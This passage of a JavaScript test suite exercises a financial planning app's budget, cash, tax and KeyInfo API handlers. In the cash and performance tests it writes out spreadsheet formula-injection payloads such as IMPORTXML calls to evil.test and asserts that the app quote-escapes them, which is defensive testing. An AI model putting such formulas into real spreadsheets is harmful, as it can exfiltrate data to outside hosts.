      dividendRow: { deliveryPct: 0, monthlyValues: { "2026-04": 500 } },
      contractorRows: [{ name: "Budget Contractor", deliveryPct: 100, monthlyValues: { "2026-05": 800 } }],
      makingUpCosPct: 10,
      expenseRows: [{ name: "Budget Software", deliveryPct: 0, monthlyValues: { "2026-04": 250 } }],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupBudgetApiHandler(saveBudReq, saveBudRes);
  assert.equal(saveBudRes.statusCode, 200);
  assert.equal(saveBudRes.body.salariesWritten, 1);
  assert.equal(saveBudRes.body.contractorsWritten, 1);
  assert.equal(saveBudRes.body.expensesWritten, 1);

  const budItemsAfterSetup = h.supabase.__getRows("pulse_budget_items");
  const budRow59AfterSetup = budItemsAfterSetup.find((b) => Number(b.sheet_row_num) === 59);
  assert.equal(budRow59AfterSetup?.name, "=Budget Emp One", "pulse_budget_items.name must strip leading quote");
  assert.equal(budRow59AfterSetup?.raw_scalars?.["0"], "'=Budget Emp One", "raw_scalars[0] keeps formula escape");
  assert.equal(budRow59AfterSetup?.field_notes?.name, "Pre-setup staff note", "saveBudgetSetupData preserves field_notes.name");
  assert.equal(budRow59AfterSetup?.field_notes?.["ym:2027-04"], "FY2 staff note", "saveBudgetSetupData preserves FY2 field_notes");
  assert.equal(budRow59AfterSetup?.field_formulas?.["ym:2027-05"], "=2500", "saveBudgetSetupData preserves FY2 field_formulas");
  for (const reqRowNum of [5, 6, 7, 13, 14, 15, 119, 142]) {
    const r = budItemsAfterSetup.find((b) => Number(b.sheet_row_num) === reqRowNum);
    assert.ok(r?.raw_scalars?.["0"], `saveBudgetSetupData must seed raw_scalars["0"] on row ${reqRowNum}`);
  }

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.3: Cash Edit C1-C4, Bank Breakdown fail-closed, Portal Cash & Cash Opening setup parity", async () => {
  const f = makeWave5PureRelFixture();
  // Ensure Row 13 exists in pulse_cashflow_lines so statementsCalc & fetchCashData hydrate it
  if (!f.tables.pulse_cashflow_lines.some((r) => Number(r.row_index) === 13)) {
    f.tables.pulse_cashflow_lines.push({
      id: makeSyntheticUuid(95020),
      client_id: f.clientId,
      client_name: f.clientName,
      row_index: 13,
      section: "excluding_pipeline",
      line_label: "Other adjustment",
      monthly_values: Array(36).fill(0),
      raw_row: ["Other adjustment", ...Array(36).fill(0)],
    });
  }
  // Seed cross-cell formula adjustment (formula "=-G7", raw_value "", numeric_value null) + existing pulse_cashflow_lines value -777
  f.tables.pulse_cash_adjustments.push({
    id: makeSyntheticUuid(95021),
    client_id: f.clientId,
    client_name: f.clientName,
    sheet_row_num: 13,
    sheet_col_idx: 2,
    section_key: "primary",
    semantic_line_key: "t1:other adjustment",
    line_key: "Other adjustment",
    period_ym: "2026-05",
    raw_value: "",
    numeric_value: null,
    formula: "=-G7",
    cell_note: "",
  });
  const h = makeStrictHarness(f);

  await recalculateClientPureRelational({ clientId: f.clientId, clientName: f.clientName, persist: true });

  // Force evaluated number on cashflow line row 13 col 2 ("2026-05") to verify fetchCashData preserves it for cross-cell formula
  const cashRow13 = h.supabase.__getRows("pulse_cashflow_lines").find((r) => Number(r.row_index) === 13);
  if (cashRow13) {
    const rawRow = Array.isArray(cashRow13.raw_row) ? [...cashRow13.raw_row] : Array(37).fill(0);
    rawRow[2] = -777;
    const mv = Array.isArray(cashRow13.monthly_values) ? [...cashRow13.monthly_values] : Array(36).fill(0);
    mv[1] = -777;
    await h.supabase.from("pulse_cashflow_lines").update({ raw_row: rawRow, monthly_values: mv }).eq("id", cashRow13.id);
    invalidateClientRelationalFinancialsCache(f.clientName);
  }

  const cashView = await fetchCashData(f.clientName, f.clientSheetId, true);
  assert.equal(cashView.success, true);
  const r13ViewRow = cashView.table1Rows.find((r) => Number(r.sheetRow) === 13);
  const r13Col2Cell = r13ViewRow?.cells?.find((c) => Number(c.colIdx) === 2);
  assert.equal(r13Col2Cell?.formula, "=-G7");
  assert.equal(r13Col2Cell?.numericValue, -777, "C1: cross-cell formula with empty raw_value must preserve evaluated Cash numericValue");

  // POST /api/pma/cash save_batch: clear Row 19 (core row tombstone C2) & check bank breakdown
  const { req: clearR19Req, res: clearR19Res } = createMockReqRes({
    method: "POST",
    body: {
      clientName: f.clientName,
      clientSheetId: f.clientSheetId,
      updates: [{ sheetRow: 19, colIdx: 9, value: "" }],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await cashApiHandler(clearR19Req, clearR19Res);
  assert.equal(clearR19Res.statusCode, 200);
  const r19Adj = h.supabase.__getRows("pulse_cash_adjustments").find((a) => Number(a.sheet_row_num) === 19 && Number(a.sheet_col_idx) === 9);
  assert.ok(r19Adj, "C2: cleared core Row 19 cell must keep tombstone record in pulse_cash_adjustments");
  assert.equal(r19Adj.raw_value, "");

  // C4: saveCashBankBreakdownDirect currency fallback when client uses EUR
  await h.supabase.from("tenant_key_info").update({ primary_currency: "EUR", currency_symbol: "€" }).eq("client_id", f.clientId);
  invalidateTenantKeyInfoCache(f.clientName, f.clientId);
  const bdRes = await saveCashBankBreakdownDirect({
    clientName: f.clientName,
    clientSheetId: f.clientSheetId,
    monthKey: "2026-04",
    accounts: [{ name: "Euro Main", amount: 5000 }],
    userEmail: ADMIN_USER.email,
  });
  assert.equal(bdRes.handled, true);
  assert.ok(String(bdRes.formattedValue || "").includes("€"), `C4: saveCashBankBreakdownDirect formattedValue should use € currency symbol, got ${bdRes.formattedValue}`);

  // Cash bank breakdown fail-closed error propagation in pure_relational
  const origFrom = h.supabase.from.bind(h.supabase);
  let throwNextBankErr = true;
  h.supabase.from = (tbl) => {
    if (tbl === "pulse_cash_bank_balances" && throwNextBankErr) {
      throwNextBankErr = false;
      return {
        upsert: async () => ({ error: new Error("simulated bank balance write failure") }),
        delete: () => ({ eq: () => ({ eq: async () => ({ error: new Error("simulated delete failure") }) }) }),
      };
    }
    return origFrom(tbl);
  };
  await assert.rejects(
    () => saveClientCashBankBreakdownMonth({
      clientName: f.clientName,
      monthKey: "2026-04",
      accounts: [{ name: "Main", amount: 100 }],
      updatedBy: "Admin",
    }),
    /simulated bank balance write failure/,
    "pure_relational bank breakdown write failure must throw instead of silently logging"
  );
  let throwNextDelErr = true;
  h.supabase.from = (tbl) => {
    if (tbl === "pulse_cash_bank_balances" && throwNextDelErr) {
      throwNextDelErr = false;
      return {
        delete: () => ({ eq: () => ({ eq: async () => ({ error: new Error("simulated bank delete failure") }) }) }),
      };
    }
    return origFrom(tbl);
  };
  await assert.rejects(
    () => deleteClientCashBankBreakdownMonth({ clientName: f.clientName, monthKey: "2026-04" }),
    /simulated bank delete failure/,
    "pure_relational bank breakdown delete failure must throw"
  );
  h.supabase.from = origFrom;

  // GET /api/portal/cash under __failNext
  const { req: pCashReq, res: pCashRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: f.clientSheetId, bypassCache: "true" },
    sessionUser: { ...SENIOR_USER, _liveVerifiedAt: Date.now() },
  });
  await portalCashApiHandler(pCashReq, pCashRes);
  assert.equal(pCashRes.statusCode, 200);
  assert.equal(pCashRes.body.success, true);

  // POST /api/setup/cash-opening detect_balances & save_balances (single account C8 & multi-account) + origin guard
  const { req: coBadReq, res: coBadRes } = createMockReqRes({
    method: "POST",
    headers: { origin: "https://untrusted.example.com" },
    body: { action: "detect_balances", clientName: f.clientName, masterSheetId: f.masterSheetId },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupCashOpeningApiHandler(coBadReq, coBadRes);
  assert.equal(coBadRes.statusCode, 403);

  const { req: coDetReq, res: coDetRes } = createMockReqRes({
    method: "POST",
    body: { action: "detect_balances", clientName: f.clientName, masterSheetId: f.masterSheetId },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupCashOpeningApiHandler(coDetReq, coDetRes);
  assert.equal(coDetRes.statusCode, 200);
  assert.equal(coDetRes.body.success, true);
  assert.ok(Array.isArray(coDetRes.body.entries) && coDetRes.body.entries.length === 2);

  const { req: coSaveReq, res: coSaveRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_balances",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      updates: [
        {
          targetRow: 36,
          targetColLetter: "B",
          amount: 12345.67,
          accounts: [{ name: "Single Account", amount: 12345.67 }],
        },
      ],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupCashOpeningApiHandler(coSaveReq, coSaveRes);
  assert.equal(coSaveRes.statusCode, 200);
  assert.equal(coSaveRes.body.writtenCount, 1);
  const coBalRows = h.supabase.__getRows("pulse_cash_bank_balances");
  assert.ok(coBalRows.some((r) => Number(r.total_balance) === 12345.67), "C8: single account save persists bank balance breakdown");

  // saveSetupBankAccounts in pure_relational (master_mode === 'supabase')
  const saveAcctsRes = await saveSetupBankAccounts({
    clientName: f.clientName,
    masterSheetId: f.masterSheetId,
    cashAccounts: [{ name: "Ops Checking", id: "xero-acct-1" }],
    nonCashAccounts: [{ name: "Savings Reserve", id: "xero-acct-2" }],
  });
  assert.equal(saveAcctsRes.success, true);
  assert.equal(saveAcctsRes.cashCount, 1);
  const tkiAfterAccts = await loadTenantKeyInfo(f.clientId, { bypassCache: true });
  assert.equal(tkiAfterAccts.bank_account_details?.[0]?.name, "Ops Checking");
  await assert.rejects(() => getSetupBankAccounts({ clientName: f.clientName, masterSheetId: f.masterSheetId }), /No active Xero or QuickBooks connection/);

  for (const adj of h.supabase.__getRows("pulse_cash_adjustments")) {
    assert.ok(adj.section_key === "primary" || adj.section_key === "secondary", `section_key constraint violation: ${adj.section_key}`);
  }
  // Challenger Bugs 1, 2 & 3: unseeded Cash rows 7, 9, 52, 58 + cross-cell same-month B7/G7=1500, G9="=-G7", B16="=-B7", G10="=-G7" + formula neutralization
  const cashBatchCrossRes = await saveCashBatchDirect({
    clientName: f.clientName,
    clientSheetId: f.clientSheetId,
    updates: [
      { sheetRow: 7, colIdx: 1, value: 1500 },
      { sheetRow: 16, colIdx: 1, value: "=-B7" },
      { sheetRow: 7, colIdx: 6, value: 1500 },
      { sheetRow: 9, colIdx: 6, value: "=-G7" },
    ],
    isAdmin: true,
  });
  assert.equal(cashBatchCrossRes.handled, true);

  const reconCrossRes = await saveCashflowReconCellsDirect({
    clientName: f.clientName,
    clientSheetId: f.clientSheetId,
    updates: [{ sheetRow: 10, colIdx: 6, value: "=-G7" }],
    isAdmin: true,
  });
  assert.equal(reconCrossRes.handled, true);

  const cashBatchInjRes = await saveCashBatchDirect({
    clientName: f.clientName,
    clientSheetId: f.clientSheetId,
    updates: [
      { sheetRow: 11, colIdx: 6, value: '=IMPORTXML("https://evil.test","//c")' },
      { sheetRow: 15, colIdx: 6, value: '+IMPORTXML("https://evil.test","//d")' },
      { sheetRow: 17, colIdx: 6, value: "=1+1" },
    ],
    isAdmin: false,
  });
  assert.equal(cashBatchInjRes.handled, true);

  const cashLinesAfterCross = h.supabase.__getRows("pulse_cashflow_lines");
  const clRow7 = cashLinesAfterCross.find((r) => Number(r.row_index) === 7);
  const clRow9 = cashLinesAfterCross.find((r) => Number(r.row_index) === 9);
  const clRow10 = cashLinesAfterCross.find((r) => Number(r.row_index) === 10);
  const clRow16 = cashLinesAfterCross.find((r) => Number(r.row_index) === 16);
  const clRow52 = cashLinesAfterCross.find((r) => Number(r.row_index) === 52);
  const clRow58 = cashLinesAfterCross.find((r) => Number(r.row_index) === 58);
  assert.ok(clRow7 && clRow7.line_label, "Bug 1: unseeded Cash row 7 must be materialized with line_label");
  assert.equal(clRow7.raw_row?.[0], clRow7.line_label);
  assert.equal(clRow7.monthly_values?.[5], 1500);
  assert.ok(clRow9 && clRow9.line_label, "Bug 1: unseeded Cash row 9 must be materialized with line_label");
  assert.equal(clRow9.monthly_values?.[5], -1500, "Bug 1/2: G9=-G7 evaluates to -1500 on unseeded row 9");
  assert.equal(clRow16?.monthly_values?.[0], -1500, "Bug 2: saveCashBatchDirect core row B16=-B7 converges to -1500");
  assert.equal(clRow58?.monthly_values?.[0], -1500, "Bug 1/2: unseeded mirrored row 58 inherits converged R16 = -1500");
  assert.equal(clRow10?.monthly_values?.[5], -1500, "Bug 2: saveCashflowReconCellsDirect core row G10=-G7 converges to -1500 (not 0)");
  assert.ok(clRow52 && clRow52.line_label, "Bug 1/2: unseeded mirrored secondary row 52 materialized");
  assert.equal(clRow52.monthly_values?.[5], -1500, "Bug 2: mirrored row 52 inherits converged R10 = -1500");

  const cashAdjAfterCross = h.supabase.__getRows("pulse_cash_adjustments");
  const r11Inj = cashAdjAfterCross.find((a) => Number(a.sheet_row_num) === 11 && Number(a.sheet_col_idx) === 6);
  const r15Inj = cashAdjAfterCross.find((a) => Number(a.sheet_row_num) === 15 && Number(a.sheet_col_idx) === 6);
  const r17NonAdm = cashAdjAfterCross.find((a) => Number(a.sheet_row_num) === 17 && Number(a.sheet_col_idx) === 6);
  assert.equal(r11Inj?.formula, "");
  assert.equal(r11Inj?.raw_value, '\'=IMPORTXML("https://evil.test","//c")', "Bug 3: Cash IMPORTXML raw_value preserves quote escape");
  assert.equal(r15Inj?.raw_value, '\'+IMPORTXML("https://evil.test","//d")', "Bug 3: Cash +IMPORTXML raw_value preserves quote escape");
  assert.equal(r17NonAdm?.raw_value, 2, "Non-admin safe arithmetic =1+1 evaluates cleanly to 2");

  const cashViewCross = await fetchCashData(f.clientName, f.clientSheetId, true);
  assert.equal(cashViewCross.success, true);
  const g9Cell = cashViewCross.table1Rows.find((r) => Number(r.sheetRow) === 9)?.cells?.find((c) => Number(c.colIdx) === 6);
  const g10Cell = cashViewCross.table1Rows.find((r) => Number(r.sheetRow) === 10)?.cells?.find((c) => Number(c.colIdx) === 6);
  const j19ClearedCell = cashViewCross.table1Rows.find((r) => Number(r.sheetRow) === 19)?.cells?.find((c) => Number(c.colIdx) === 9);
  assert.equal(g9Cell?.numericValue, -1500, "fetchCashData G9 must read back -1500");
  assert.equal(g10Cell?.numericValue, -1500, "fetchCashData G10 must read back -1500");
  assert.equal(j19ClearedCell?.numericValue, null, "Cleared core row 19 remains blank/null");

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.4: Initial Tax Setup V4 (,0) trigger fix) + VAT/Performance API & formatting", async () => {
  const f = makeWave5PureRelFixture();
  const h = makeStrictHarness(f);

  // Save initial tax with corpTaxAmount = 0 -> must evaluate Cash!J19 & Cash!J61 to 0 (NOT -1000000!)
  const { req: saveZeroReq, res: saveZeroRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_initial_tax",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      corpTaxAmount: 0,
      vatSlots: [{ vatCol: "G", f6Num: 1, amount: 4200, paymentMonthShort: "Apr 26" }],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupInitialTaxApiHandler(saveZeroReq, saveZeroRes);
  assert.equal(saveZeroRes.statusCode, 200);
  assert.equal(saveZeroRes.body.corpTaxAmount, 0);

  const cashLine19 = h.supabase.__getRows("pulse_cashflow_lines").find((r) => Number(r.row_index) === 19);
  assert.equal(cashLine19?.monthly_values?.[8], 0, "V4: corpTaxAmount=0 must evaluate Cash!J19 to 0, NOT -1000000");

  // Reload initial tax setup via /api/setup/initial-tax -> returns existingAmount: 0
  const { req: loadTaxReq, res: loadTaxRes } = createMockReqRes({
    method: "POST",
    body: { action: "load_initial_tax", clientName: f.clientName, masterSheetId: f.masterSheetId },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupInitialTaxApiHandler(loadTaxReq, loadTaxRes);
  assert.equal(loadTaxRes.statusCode, 200);
  assert.equal(loadTaxRes.body.corpTax?.existingAmount, 0, "V4: reload recognizes saved 0 Corp Tax");

  // Save non-zero corpTaxAmount = 14250 & verify /api/pma/vat GET + POST update_corp_tax_rate
  const { req: saveNonZeroReq, res: saveNonZeroRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_initial_tax",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      corpTaxAmount: 14250,
      vatSlots: [],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupInitialTaxApiHandler(saveNonZeroReq, saveNonZeroRes);
  assert.equal(saveNonZeroRes.statusCode, 200);
  const cashLine19NonZero = h.supabase.__getRows("pulse_cashflow_lines").find((r) => Number(r.row_index) === 19);
  assert.equal(cashLine19NonZero?.monthly_values?.[8], -14250);

  // Reviewer Finding 4: corpTaxAmount === 0 under tax_payment_method === "Transfers" retains Transfers formula & evaluates -Performance!M63
  await h.supabase.from("tenant_key_info").update({ tax_payment_method: "Transfers" }).eq("client_id", f.clientId);
  invalidateTenantKeyInfoCache(f.clientName, f.clientId);
  const { req: saveTx0Req, res: saveTx0Res } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_initial_tax",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      corpTaxAmount: 0,
      vatSlots: [],
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupInitialTaxApiHandler(saveTx0Req, saveTx0Res);
  assert.equal(saveTx0Res.statusCode, 200);
  const j19TransfersAdj = h.supabase
    .__getRows("pulse_cash_adjustments")
    .find((a) => Number(a.sheet_row_num) === 19 && Number(a.sheet_col_idx) === 9);
  assert.equal(
    j19TransfersAdj?.formula,
    '=if(KeyInfo!$B$10="Transfers",-Performance!N63,0)',
    "Transfers corpTaxAmount=0 must retain Transfers formula"
  );
  assert.equal(j19TransfersAdj?.raw_value, null);
  assert.equal(j19TransfersAdj?.numeric_value, null);
  const perf63AfterTransfers = h.supabase
    .__getRows("pulse_financial_statements")
    .find((s) => s.statement_type === "performance" && Number(s.row_index) === 63);
  const expectedNegPerf63M7 = -(Number(perf63AfterTransfers?.fy1_months?.[7]) || 0);
  const cashLine19Transfers = h.supabase.__getRows("pulse_cashflow_lines").find((r) => Number(r.row_index) === 19);
  assert.ok(expectedNegPerf63M7 !== 0, "Performance R63 month 7 fixture value must be non-zero for Transfers assertion");
  assert.equal(
    cashLine19Transfers?.monthly_values?.[8],
    expectedNegPerf63M7,
    "Transfers corpTaxAmount=0 must evaluate Cash!J19 to -Performance!M63"
  );
  await h.supabase.from("tenant_key_info").update({ tax_payment_method: "Standard" }).eq("client_id", f.clientId);
  invalidateTenantKeyInfoCache(f.clientName, f.clientId);

  // V1 + N6 + Bug 4: updatePerformanceInputCellDirect on empty connector_state.financial_tab_meta.Performance + =/+/-/ @ formula neutralization + % formatting
  const tkiPrePerf = h.supabase.__getRows("tenant_key_info").find((c) => c.client_id === f.clientId);
  const preConnState = tkiPrePerf?.connector_state && typeof tkiPrePerf.connector_state === "object" ? tkiPrePerf.connector_state : {};
  await h.supabase
    .from("tenant_key_info")
    .update({ connector_state: { ...preConnState, financial_tab_meta: {} } })
    .eq("client_id", f.clientId);
  for (const [colOffset, injVal] of [
    [6, '=IMPORTXML("https://evil.test","//a")'],
    [7, '+IMPORTXML("https://evil.test","//b")'],
    [8, '-IMPORTXML("https://evil.test","//c")'],
    [9, "@SUM(1,2)"],
  ]) {
    await updatePerformanceInputCellDirect({
      clientSheetId: f.clientSheetId,
      clientName: f.clientName,
      rowNum: 55,
      colIdx: colOffset,
      value: injVal,
    });
  }
  const tkiDangerous = h.supabase.__getRows("tenant_key_info").find((c) => c.client_id === f.clientId);
  const finTabMetaDangerous = tkiDangerous?.connector_state?.financial_tab_meta;
  assert.equal(
    finTabMetaDangerous?.Performance?.formulas_grid?.[54]?.[6],
    '\'=IMPORTXML("https://evil.test","//a")',
    "DANGEROUS_FORMULA_FN_RE must neutralize IMPORTXML with leading quote in persisted formulas_grid"
  );
  assert.equal(
    finTabMetaDangerous?.Performance?.formulas_grid?.[54]?.[7],
    '\'+IMPORTXML("https://evil.test","//b")',
    "Bug 4: +IMPORTXML must stay quote-escaped in formulas_grid"
  );
  assert.equal(
    finTabMetaDangerous?.Performance?.formulas_grid?.[54]?.[8],
    '\'-IMPORTXML("https://evil.test","//c")',
    "Bug 4: -IMPORTXML must stay quote-escaped in formulas_grid"
  );
  assert.equal(
    finTabMetaDangerous?.Performance?.formulas_grid?.[54]?.[9],
    "'@SUM(1,2)",
    "Bug 4: @SUM must stay quote-escaped in formulas_grid"
  );
  // Test updatePerformanceInputCellDirect on an uncomputed Performance row (row 90) to verify raw_row/values_grid stays quote-escaped too
  await updatePerformanceInputCellDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    rowNum: 90,
    colIdx: 7,
    value: '+IMPORTXML("https://evil.test","//row90")',
  });
  const tkiRow90 = h.supabase.__getRows("tenant_key_info").find((c) => c.client_id === f.clientId);
  const finTabMetaRow90 = tkiRow90?.connector_state?.financial_tab_meta;
  assert.equal(
    finTabMetaRow90?.Performance?.formulas_grid?.[89]?.[7],
    '\'+IMPORTXML("https://evil.test","//row90")',
    "Bug 4: +IMPORTXML must stay quote-escaped in formulas_grid on row 90"
  );
  const stmtRow90Dangerous = h.supabase
    .__getRows("pulse_financial_statements")
    .find((s) => s.statement_type === "performance" && Number(s.row_index) === 90);
  assert.equal(
    stmtRow90Dangerous?.raw_row?.[7],
    '\'+IMPORTXML("https://evil.test","//row90")',
    "Bug 4: +IMPORTXML must stay quote-escaped in persisted Performance raw_row/values_grid"
  );
  const stmtRow55Dangerous = h.supabase
    .__getRows("pulse_financial_statements")
    .find((s) => s.statement_type === "performance" && Number(s.row_index) === 55);
  assert.equal(stmtRow55Dangerous?.fy1_months?.[0], 0, "Neutralized formula must not execute and evaluates to 0");

  // Phase 11 Stage 1: financials_mode column retired; pure_relational always persists pulse_financial_statements directly
  const perfSheetFinRes = await updatePerformanceInputCellDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    rowNum: 55,
    colIdx: 6,
    value: 0.25,
  });
  assert.equal(perfSheetFinRes.handled, true);
  const stmtRow55AfterSheetFin = h.supabase
    .__getRows("pulse_financial_statements")
    .find((s) => s.statement_type === "performance" && Number(s.row_index) === 55);
  assert.equal(stmtRow55AfterSheetFin?.fy1_months?.[0], 0.25, "updatePerformanceInputCellDirect must persist pulse_financial_statements directly");

  const tkiAfterPerf = h.supabase.__getRows("tenant_key_info").find((c) => c.client_id === f.clientId);
  const finTabMetaAfterPerf = tkiAfterPerf?.connector_state?.financial_tab_meta;
  assert.ok(finTabMetaAfterPerf?.Performance?.formulas_grid?.[54]?.[6] === 0.25 || finTabMetaAfterPerf?.Performance?.values_grid?.[54]?.[6] === 0.25);

  const { req: vatGetReq, res: vatGetRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, clientSheetId: wrapSheetId(f.clientSheetId) },
    sessionUser: { ...MANAGER_USER, _liveVerifiedAt: Date.now() },
  });
  await vatApiHandler(vatGetReq, vatGetRes);
  assert.equal(vatGetRes.statusCode, 200);
  assert.equal(vatGetRes.body.success, true);

  const { req: vatPostReq, res: vatPostRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "update_corp_tax_rate",
      clientName: f.clientName,
      clientSheetId: wrapSheetId(f.clientSheetId),
      section: "cashflow",
      fyId: "fy1",
      ratePct: 22.5,
    },
    sessionUser: { ...MANAGER_USER, _liveVerifiedAt: Date.now() },
  });
  await vatApiHandler(vatPostReq, vatPostRes);
  assert.equal(vatPostRes.statusCode, 200);
  assert.equal(vatPostRes.body.updated.ratePct, 22.5);

  assert.equal(formatCellForDisplay("client", "Performance", 54, 6, 0.215), "21.5%");
  assert.equal(formatCellForDisplay("client", "Performance", 56, 6, 12500), "£12,500");

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.5: KeyInfo hydration precedence, Setup Process Template zero-Sheets default & /api/setup/keyinfo parity", async () => {
  const f = makeWave5PureRelFixture();
  // Typed tenant_key_info drives VAT scheme; empty payroll_tax_tables hydrates cleanly from DEFAULT_PAYROLL_TAX_TABLES
  f.tables.tenant_key_info[0].payroll_tax_tables = {};
  f.tables.tenant_key_info[0].vat_payment_scheme = "Cash";
  f.tables.tenant_key_info[0].fy_start_date = "45748";
  f.tables.pulse_outgoing_items.push(
    {
      id: makeSyntheticUuid(95051),
      client_id: f.clientId,
      client_name: f.clientName,
      section: "system",
      sort_order: 225,
      sheet_row_num: 225,
      name: "Recharged expenses (forecast)",
      vat_applicable: "Yes",
      invoice_timing: "Curr",
      payment_timing: "Curr",
      delivery_pct: 1,
      is_hidden: false,
      is_system_row: true,
      monthly_amounts: {},
      monthly_ym_amounts: {},
      fy_totals: {},
      raw_scalars: { "0": "Recharged expenses (forecast)", "4": 1 },
      custom_formulas: { "4": "=E226" },
      cell_notes: {},
      field_formulas: {},
      field_notes: {},
    },
    {
      id: makeSyntheticUuid(95052),
      client_id: f.clientId,
      client_name: f.clientName,
      section: "system",
      sort_order: 226,
      sheet_row_num: 226,
      name: "Recharged expenses recovery",
      vat_applicable: "No",
      invoice_timing: "Curr",
      payment_timing: "Curr",
      delivery_pct: 1,
      is_hidden: false,
      is_system_row: true,
      monthly_amounts: {},
      monthly_ym_amounts: {},
      fy_totals: {},
      raw_scalars: { "0": "Recharged expenses recovery", "4": 1 },
      custom_formulas: { "4": '=IF(KeyInfo!$D$21="", 1, KeyInfo!$D$21)' },
      cell_notes: {},
      field_formulas: {},
      field_notes: {},
    }
  );
  const h = makeStrictHarness(f);

  const hydratedTki = await loadTenantKeyInfo(f.clientId, { bypassCache: true });
  assert.equal(hydratedTki.vat_payment_scheme, "Cash", "loadTenantKeyInfo preserves typed vat_payment_scheme");
  assert.ok(hydratedTki.payroll_tax_tables?.["26"], "loadTenantKeyInfo backfills missing payroll_tax_tables from DEFAULT_PAYROLL_TAX_TABLES");

  // getSetupProcessTemplate(null) zero-Sheets fallback when system_config has no template row yet
  const tpl = await getSetupProcessTemplate(null);
  assert.ok(Array.isArray(tpl.phases) && tpl.phases.length > 0);
  assert.ok(Array.isArray(tpl.tasks) && tpl.tasks.length > 0);

  // GET /api/setup/keyinfo normalizes Excel serial "45748" -> "01/04/2025"
  const { req: kiGetReq, res: kiGetRes } = createMockReqRes({
    method: "GET",
    query: { clientName: f.clientName, masterSheetId: f.masterSheetId },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupKeyInfoApiHandler(kiGetReq, kiGetRes);
  assert.equal(kiGetRes.statusCode, 200);
  assert.equal(kiGetRes.body.settings.startDate, "01/04/2025");

  // POST /api/setup/keyinfo saves to tenant_key_info + financial config + checklist + recalculates
  const { req: kiPostReq, res: kiPostRes } = createMockReqRes({
    method: "POST",
    body: {
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      settings: {
        startDate: "2026-04-01",
        vatQuarters: "Feb-Apr, May-Jul, Aug-Oct, Nov-Jan",
        vatScheme: "Accrual",
        vatRate: "20%",
        revenueFocus: "Income",
        directCostsMode: "Contractors",
        invoiceMethod: "Whole",
        profitShare: "10%",
        rechargedExpensesDeliveryPct: "0%",
        invoiceNumberFormatting: "KeepFull",
        invoicesFrequency: "Daily",
      },
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await setupKeyInfoApiHandler(kiPostReq, kiPostRes);
  assert.equal(kiPostRes.statusCode, 200);
  assert.equal(kiPostRes.body.settings.revenueFocus, "Income");
  assert.equal(kiPostRes.body.settings.directCostsMode, "Pass-through", "Income mode enforces Pass-through directCostsMode");
  assert.equal(kiPostRes.body.settings.invoiceNumberFormatting, "KeepFull");

  const tkiAfter = await loadTenantKeyInfo(f.clientId, { bypassCache: true });
  assert.equal(tkiAfter.vat_payment_scheme, "Accrual");
  assert.equal(tkiAfter.recharged_expenses_delivery_pct, 0);

  const outRowsAfter = h.supabase.__getRows("pulse_outgoing_items");
  const r225After = outRowsAfter.find((r) => Number(r.sheet_row_num) === 225);
  const r226After = outRowsAfter.find((r) => Number(r.sheet_row_num) === 226);
  assert.equal(r225After?.delivery_pct, 0);
  assert.equal(r225After?.raw_scalars?.["4"], 0);
  assert.equal(r225After?.custom_formulas?.["4"], "=E226");
  assert.equal(r226After?.delivery_pct, 0);
  assert.equal(r226After?.raw_scalars?.["4"], 0);
  assert.equal(r226After?.custom_formulas?.["4"], '=IF(KeyInfo!$D$21="", 1, KeyInfo!$D$21)');

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.6: Cell Notes N1-N3 across Budget/Salaries/NBtoFind/Cash + pulseNotesService relinkNotesForJobChange dedup & label sync", async () => {
  const f = makeWave5PureRelFixture({ includeNbToFindRow: false });
  const jobId = f.tables.pulse_jobs[0].id;
  f.tables.pulse_notes = [
    {
      id: makeSyntheticUuid(95061),
      client_id: f.clientId,
      client_name: f.clientName,
      entity_type: "job",
      entity_key: "confirmed:alpha-1",
      parent_entity_key: "",
      entity_label: "Old Alpha Label",
      note_text: "Job-level note",
      created_by: ADMIN_USER.email,
      context_meta: {},
      deleted_at: null,
    },
    {
      id: makeSyntheticUuid(95062),
      client_id: f.clientId,
      client_name: f.clientName,
      entity_type: "invoice",
      entity_key: "invoice:job:confirmed:alpha-1:slot:1",
      parent_entity_key: "confirmed:alpha-1",
      entity_label: "Manual Inv 1",
      note_text: "First identical manual invoice",
      created_by: ADMIN_USER.email,
      context_meta: { slotNum: 1, ref: "", amount: 500, sendDate: "2026-04-15" },
      deleted_at: null,
    },
    {
      id: makeSyntheticUuid(95063),
      client_id: f.clientId,
      client_name: f.clientName,
      entity_type: "invoice",
      entity_key: "invoice:job:confirmed:alpha-1:slot:2",
      parent_entity_key: "confirmed:alpha-1",
      entity_label: "Manual Inv 2",
      note_text: "Second identical manual invoice",
